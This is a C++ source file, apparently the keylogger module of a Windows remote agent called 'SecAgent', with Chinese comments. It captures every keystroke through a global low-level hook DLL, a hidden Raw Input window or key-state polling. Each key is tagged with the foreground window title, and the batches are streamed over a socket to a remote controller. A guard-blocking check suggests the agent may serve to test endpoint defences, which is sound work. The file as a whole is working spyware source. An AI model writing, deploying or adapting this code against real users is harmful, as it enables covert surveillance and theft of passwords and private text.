#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#ifndef NOMINMAX
#define NOMINMAX
#endif
#include <winsock2.h>
#include <windows.h>

#include <algorithm>
#include <chrono>
#include <cstring>
#include <iterator>
#include <mutex>
#include <string>
#include <vector>

#include "mod_keylog.h"
#include "guard_bridge.h"
#include "net_utils.h"
#include "pipe_protocol.h"
#include "protocol.h"
#include "str_utils.h"

namespace sec {
namespace {

constexpr UINT_PTR KEYLOG_FLUSH_TIMER = 0x4B4C;
constexpr UINT KEYLOG_FLUSH_INTERVAL_MS = 350;

Keylogger* g_active_keylogger = nullptr;
HHOOK g_keyboard_hook = nullptr;
DWORD g_hook_thread_id = 0;
HMODULE g_keyhook_dll = nullptr;

struct PendingLowLevelKey {
    uint32_t vk;
    uint32_t scan;
};
constexpr size_t LOW_LEVEL_RING_CAPACITY = 1024;
PendingLowLevelKey g_low_level_ring[LOW_LEVEL_RING_CAPACITY];
size_t g_low_level_head = 0;
size_t g_low_level_tail = 0;

std::string WideToUtf8(const std::wstring& text) {
    if (text.empty()) return {};
    const int size = WideCharToMultiByte(CP_UTF8, 0, text.data(),
                                         static_cast<int>(text.size()),
                                         nullptr, 0, nullptr, nullptr);
    if (size <= 0) return {};
    std::string result(static_cast<size_t>(size), '\0');
    WideCharToMultiByte(CP_UTF8, 0, text.data(), static_cast<int>(text.size()),
                        result.data(), size, nullptr, nullptr);
    return result;
}

std::string CurrentWindowTitle() {
    HWND foreground = GetForegroundWindow();
    if (!foreground) return {};
    wchar_t title[512]{};
    const int count = GetWindowTextW(foreground, title, static_cast<int>(std::size(title)));
    if (count <= 0) return {};
    return WideToUtf8(std::wstring(title, static_cast<size_t>(count)));
}

std::string VkToText(uint32_t vk, uint32_t scan) {
    // 不使用 ToUnicodeEx/GetKeyboardState：它们在非 UI 工作线程和输入法组合态
    // 下依赖线程键盘状态且可能返回负值/引发异常。这里按常见 US 键盘布局做
    // 无副作用映射，保证录到的每个物理/注入 VK 至少有一个稳定的可读标记。
    const bool shift = (GetAsyncKeyState(VK_SHIFT) & 0x8000) != 0;
    const bool caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
    if (vk >= 'A' && vk <= 'Z') {
        char ch = static_cast<char>(vk);
        if (shift != caps) ch = static_cast<char>(ch - 'A' + 'a');
        return std::string(1, ch);
    }
    if (vk >= '0' && vk <= '9') {
        static const char shifted[] = ")!@#$%^&*(";
        return std::string(1, shift ? shifted[vk - '0'] : static_cast<char>(vk));
    }
    switch (vk) {
        case VK_RETURN: return "[Enter]";
        case VK_BACK: return "[Backspace]";
        case VK_TAB: return "[Tab]";
        case VK_ESCAPE: return "[Esc]";
        case VK_SPACE: return " ";
        case VK_OEM_1: return shift ? ":" : ";";
        case VK_OEM_PLUS: return shift ? "+" : "=";
        case VK_OEM_COMMA: return shift ? "<" : ",";
        case VK_OEM_MINUS: return shift ? "_" : "-";
        case VK_OEM_PERIOD: return shift ? ">" : ".";
        case VK_OEM_2: return shift ? "?" : "/";
        case VK_OEM_3: return shift ? "~" : "`";
        case VK_OEM_4: return shift ? "{" : "[";
        case VK_OEM_5: return shift ? "|" : "\\";
        case VK_OEM_6: return shift ? "}" : "]";
        case VK_OEM_7: return shift ? "\"" : "'";
        case VK_LEFT: return "[Left]";
        case VK_RIGHT: return "[Right]";
        case VK_UP: return "[Up]";
        case VK_DOWN: return "[Down]";
        case VK_DELETE: return "[Delete]";
        case VK_HOME: return "[Home]";
        case VK_END: return "[End]";
        case VK_SHIFT:
        case VK_LSHIFT:
        case VK_RSHIFT: return "[Shift]";
        case VK_CONTROL:
        case VK_LCONTROL:
        case VK_RCONTROL: return "[Ctrl]";
        case VK_MENU:
        case VK_LMENU:
        case VK_RMENU: return "[Alt]";
        default: break;
    }
    if (vk >= VK_F1 && vk <= VK_F24) return "[F" + std::to_string(vk - VK_F1 + 1) + "]";
    (void)scan;
    return "[VK_" + std::to_string(vk) + "]";
}

void RecordKey(uint32_t vk, uint32_t scan) {
    if (!g_active_keylogger) return;
    KeylogEvent event;
    event.timestamp = CurrentTimestamp();
    event.window_title = CurrentWindowTitle();
    event.text = VkToText(vk, scan);
    g_active_keylogger->PushEvent(event);
}

void DrainLowLevelKeys() {
    while (g_low_level_tail != g_low_level_head) {
        const PendingLowLevelKey pending = g_low_level_ring[g_low_level_tail % LOW_LEVEL_RING_CAPACITY];
        ++g_low_level_tail;
        RecordKey(pending.vk, pending.scan);
    }
}

} // namespace

Keylogger::~Keylogger() { Stop(); }

void Keylogger::MarkStartResult(bool ok, const std::string& error) {
    {
        std::lock_guard<std::mutex> lk(start_mtx_);
        start_done_ = true;
        start_ok_ = ok;
        start_error_ = error;
    }
    start_cv_.notify_all();
}

bool Keylogger::Start(SOCKET sock, uint32_t session_id, uint32_t req_id,
                      bool use_raw_input, bool use_polling, std::string& error) {
    if (running_.load() || worker_.joinable()) {
        error = "键盘记录已经在运行";
        return false;
    }
    sock_ = sock;
    session_id_ = session_id;
    req_id_ = req_id;
    use_raw_input_ = use_raw_input;
    use_polling_ = use_polling;
    {
        std::lock_guard<std::mutex> lk(start_mtx_);
        start_done_ = false;
        start_ok_ = false;
        start_error_.clear();
    }
    {
        std::lock_guard<std::mutex> lk(queue_mtx_);
        queue_.clear();
    }
    running_.store(true);
    worker_ = std::thread([this]() {
        if (use_polling_) RunPolling();
        else if (use_raw_input_) RunRawInput();
        else RunLowLevel();
    });
    std::unique_lock<std::mutex> lk(start_mtx_);
    const bool done = start_cv_.wait_for(lk, std::chrono::seconds(3), [this] { return start_done_; });
    if (!done || !start_ok_) {
        error = done ? start_error_ : "键盘记录线程启动超时";
        lk.unlock();
        running_.store(false);
        if (worker_.joinable()) {
            if (worker_.get_id() == std::this_thread::get_id()) worker_.detach();
            else worker_.join();
        }
        return false;
    }
    return true;
}

void Keylogger::RunPolling() {
    using GetAsyncKeyStateFn = SHORT (WINAPI *)(int);
    using MapVirtualKeyFn = UINT (WINAPI *)(UINT, UINT);
    HMODULE user32 = GetModuleHandleW(L"user32.dll");
    auto get_async = user32 ? reinterpret_cast<GetAsyncKeyStateFn>(
        GetProcAddress(user32, "GetAsyncKeyState")) : nullptr;
    auto map_vk = user32 ? reinterpret_cast<MapVirtualKeyFn>(
        GetProcAddress(user32, "MapVirtualKeyW")) : nullptr;
    if (!get_async || !map_vk) {
        MarkStartResult(false, "GetAsyncKeyState/MapVirtualKeyW 不可用");
        running_.store(false);
        return;
    }
    bool was_down[256]{};
    MarkStartResult(true, {});
    while (running_.load()) {
        for (int vk = 1; vk < 255; ++vk) {
            const bool down = (get_async(vk) & 0x8000) != 0;
            if (down && !was_down[vk]) {
                RecordKey(static_cast<uint32_t>(vk), map_vk(static_cast<UINT>(vk), 0));
            }
            was_down[vk] = down;
        }
        Flush();
        std::this_thread::sleep_for(std::chrono::milliseconds(15));
    }
    Flush();
    running_.store(false);
}

void Keylogger::Stop() {
    if (!running_.exchange(false)) {
        if (worker_.joinable()) {
            if (worker_.get_id() != std::this_thread::get_id()) worker_.join();
        }
        return;
    }
    if (use_raw_input_) {
        if (raw_hwnd_) PostMessageW(raw_hwnd_, WM_CLOSE, 0, 0);
    } else if (worker_tid_ != 0) {
        PostThreadMessageW(worker_tid_, WM_QUIT, 0, 0);
    }
    if (worker_.joinable()) {
        if (worker_.get_id() != std::this_thread::get_id()) worker_.join();
        else worker_.detach();
    }
    raw_hwnd_ = nullptr;
    worker_tid_ = 0;
}

void Keylogger::PushEvent(const KeylogEvent& event) {
    std::lock_guard<std::mutex> lk(queue_mtx_);
    queue_.push_back(event);
    if (queue_.size() > 2000) queue_.erase(queue_.begin(), queue_.begin() + 500);
}

void Keylogger::Flush() {
    std::vector<KeylogEvent> events;
    {
        std::lock_guard<std::mutex> lk(queue_mtx_);
        events.swap(queue_);
    }
    if (events.empty()) return;
    std::string payload;
    for (const auto& event : events) {
        payload += event.timestamp;
        payload += " | ";
        payload += event.window_title;
        payload += " | ";
        payload += event.text;
        payload += "\n";
    }
    SendTextPacket(sock_, CMD_KEYLOG_DATA, req_id_, SEC_STATUS_OK, payload);
}

void WINAPI Keylogger::OnLowLevelKey(DWORD vk, DWORD scan, DWORD) {
    if (!g_active_keylogger || !g_active_keylogger->running_.load()) return;
    // 低层钩子回调只写定长内存环；文本转换、窗口标题和堆分配全部推迟到
    // 同一线程的消息循环定时器，避免用户态回调超时或阻塞输入链路。
    if (g_low_level_head - g_low_level_tail >= LOW_LEVEL_RING_CAPACITY) {
        ++g_low_level_tail;
    }
    g_low_level_ring[g_low_level_head % LOW_LEVEL_RING_CAPACITY] = {vk, scan};
    ++g_low_level_head;
}

void Keylogger::RunLowLevel() {
    g_active_keylogger = this;
    worker_tid_ = GetCurrentThreadId();
    g_low_level_head = 0;
    g_low_level_tail = 0;
    sec::guard_bridge::SetContext(session_id_, req_id_, 0);
    // 全局 WH_KEYBOARD_LL 的钩子过程必须位于 DLL。KeyHookDll 只负责把按键
    // 投递到 Agent 的定长内存环，不包含业务逻辑或文件/网络等待。
    if (!g_keyhook_dll) {
        wchar_t exe_path[32768]{};
        const DWORD path_len = GetModuleFileNameW(nullptr, exe_path,
                                                  static_cast<DWORD>(std::size(exe_path)));
        std::wstring dll_path(exe_path, path_len);
        const size_t slash = dll_path.find_last_of(L"\\/");
        dll_path = (slash == std::wstring::npos ? L"." : dll_path.substr(0, slash)) +
                   L"\\KeyHookDll.dll";
        g_keyhook_dll = LoadLibraryW(dll_path.c_str());
    }
    using InstallFn = HHOOK (WINAPI *)(void (WINAPI *)(DWORD, DWORD, DWORD));
    using UninstallFn = void (WINAPI *)(HHOOK);
    auto install_fn = g_keyhook_dll
        ? reinterpret_cast<InstallFn>(GetProcAddress(g_keyhook_dll, "SecKeyHookInstall"))
        : nullptr;
    g_keyboard_hook = install_fn ? install_fn(&Keylogger::OnLowLevelKey) : nullptr;
    sec::guard_bridge::ClearContext();
    if (!g_keyboard_hook) {
        const uint32_t last = guard_bridge::LastDecision();
        const bool blocked = last != 0xFFFFFFFFu && last != GUARD_DECISION_ALLOW;
        MarkStartResult(false, std::string(blocked ? "GUARD_BLOCKED|" : "") +
                              "SetWindowsHookExW(WH_KEYBOARD_LL) 失败，GetLastError=" +
                              std::to_string(GetLastError()));
        running_.store(false);
        g_active_keylogger = nullptr;
        return;
    }
    // 注意：SetTimer(hwnd=NULL) 返回实际 timer id，后续 WM_TIMER 的 wParam 是这个
    // 返回值，不保证等于请求的 nIDEvent。写错比较条件会把 WM_TIMER 当普通消息
    // DispatchMessage，导致线程定时器异常。
    auto uninstall_hook = [&]() {
        if (!g_keyboard_hook) return;
        auto uninstall_fn = g_keyhook_dll
            ? reinterpret_cast<UninstallFn>(GetProcAddress(g_keyhook_dll, "SecKeyHookUninstall"))
            : nullptr;
        if (uninstall_fn) uninstall_fn(g_keyboard_hook);
        else UnhookWindowsHookEx(g_keyboard_hook);
        g_keyboard_hook = nullptr;
    };
    const UINT_PTR timer_id = SetTimer(nullptr, KEYLOG_FLUSH_TIMER, KEYLOG_FLUSH_INTERVAL_MS, nullptr);
    if (timer_id == 0) {
        uninstall_hook();
        MarkStartResult(false, "SetTimer 创建键盘记录刷新定时器失败");
        running_.store(false);
        g_active_keylogger = nullptr;
        return;
    }
    MarkStartResult(true, {});
    MSG msg{};
    while (GetMessageW(&msg, nullptr, 0, 0) > 0) {
        if (msg.message == WM_TIMER && msg.wParam == timer_id) {
            DrainLowLevelKeys();
            Flush();
            continue;
        }
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }
    KillTimer(nullptr, timer_id);
    uninstall_hook();
    DrainLowLevelKeys();
    Flush();
    g_active_keylogger = nullptr;
    running_.store(false);
}

LRESULT CALLBACK Keylogger::RawWndProc(HWND hwnd, UINT msg, WPARAM wparam, LPARAM lparam) {
    auto* self = reinterpret_cast<Keylogger*>(GetWindowLongPtrW(hwnd, GWLP_USERDATA));
    if (msg == WM_CREATE) {
        auto* create = reinterpret_cast<CREATESTRUCTW*>(lparam);
        self = static_cast<Keylogger*>(create->lpCreateParams);
        SetWindowLongPtrW(hwnd, GWLP_USERDATA, reinterpret_cast<LONG_PTR>(self));
        return 0;
    }
    if (msg == WM_INPUT && self) {
        UINT size = sizeof(RAWINPUT);
        RAWINPUT input{};
        if (GetRawInputData(reinterpret_cast<HRAWINPUT>(lparam), RID_INPUT, &input,
                            &size, sizeof(RAWINPUTHEADER)) != static_cast<UINT>(-1)) {
            if (input.header.dwType == RIM_TYPEKEYBOARD) {
                const RAWKEYBOARD& keyboard = input.data.keyboard;
                if (keyboard.Message == WM_KEYDOWN || keyboard.Message == WM_SYSKEYDOWN) {
                    RecordKey(keyboard.VKey, keyboard.MakeCode);
                }
            }
        }
        return DefWindowProcW(hwnd, msg, wparam, lparam);
    }
    if (msg == WM_TIMER && wparam == KEYLOG_FLUSH_TIMER && self) {
        self->Flush();
        return 0;
    }
    if (msg == WM_CLOSE) {
        DestroyWindow(hwnd);
        return 0;
    }
    if (msg == WM_DESTROY) {
        if (self) self->raw_hwnd_ = nullptr;
        PostQuitMessage(0);
        return 0;
    }
    return DefWindowProcW(hwnd, msg, wparam, lparam);
}

void Keylogger::RunRawInput() {
    g_active_keylogger = this;
    worker_tid_ = GetCurrentThreadId();
    const wchar_t* class_name = L"SecAgentRawInputHiddenClass";
    HINSTANCE instance = GetModuleHandleW(nullptr);
    WNDCLASSEXW wc{};
    wc.cbSize = sizeof(wc);
    wc.lpfnWndProc = RawWndProc;
    wc.hInstance = instance;
    wc.lpszClassName = class_name;
    RegisterClassExW(&wc); // 第二次启动时可能已存在，忽略该错误
    HWND hwnd = CreateWindowExW(0, class_name, L"SecAgent RawInput", WS_OVERLAPPED,
                                0, 0, 0, 0, nullptr, nullptr, instance, this);
    if (!hwnd) {
        MarkStartResult(false, "创建 Raw Input 隐藏窗口失败，GetLastError=" +
                              std::to_string(GetLastError()));
        running_.store(false);
        g_active_keylogger = nullptr;
        return;
    }
    raw_hwnd_ = hwnd;
    RAWINPUTDEVICE rid{};
    rid.usUsagePage = 0x01;
    rid.usUsage = 0x06;
    rid.dwFlags = RIDEV_INPUTSINK;
    rid.hwndTarget = hwnd;
    sec::guard_bridge::SetContext(session_id_, req_id_, 0);
    if (!RegisterRawInputDevices(&rid, 1, sizeof(rid))) {
        const DWORD err = GetLastError();
        const uint32_t last = guard_bridge::LastDecision();
        sec::guard_bridge::ClearContext();
        const bool blocked = last != 0xFFFFFFFFu && last != GUARD_DECISION_ALLOW;
        DestroyWindow(hwnd);
        MarkStartResult(false, std::string(blocked ? "GUARD_BLOCKED|" : "") +
                              "RegisterRawInputDevices(RIDEV_INPUTSINK) 失败，GetLastError=" +
                              std::to_string(err));
        running_.store(false);
        g_active_keylogger = nullptr;
        return;
    }
    sec::guard_bridge::ClearContext();
    SetTimer(hwnd, KEYLOG_FLUSH_TIMER, KEYLOG_FLUSH_INTERVAL_MS, nullptr);
    MarkStartResult(true, {});
    MSG msg{};
    while (GetMessageW(&msg, nullptr, 0, 0) > 0) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }
    KillTimer(hwnd, KEYLOG_FLUSH_TIMER);
    // 注销本线程注册的原始输入设备，避免 hwnd 销毁后残留目标窗口。
    RAWINPUTDEVICE remove{};
    remove.usUsagePage = 0x01;
    remove.usUsage = 0x06;
    remove.dwFlags = RIDEV_REMOVE;
    remove.hwndTarget = nullptr;
    RegisterRawInputDevices(&remove, 1, sizeof(remove));
    if (IsWindow(hwnd)) DestroyWindow(hwnd);
    Flush();
    g_active_keylogger = nullptr;
    running_.store(false);
}

} // namespace sec
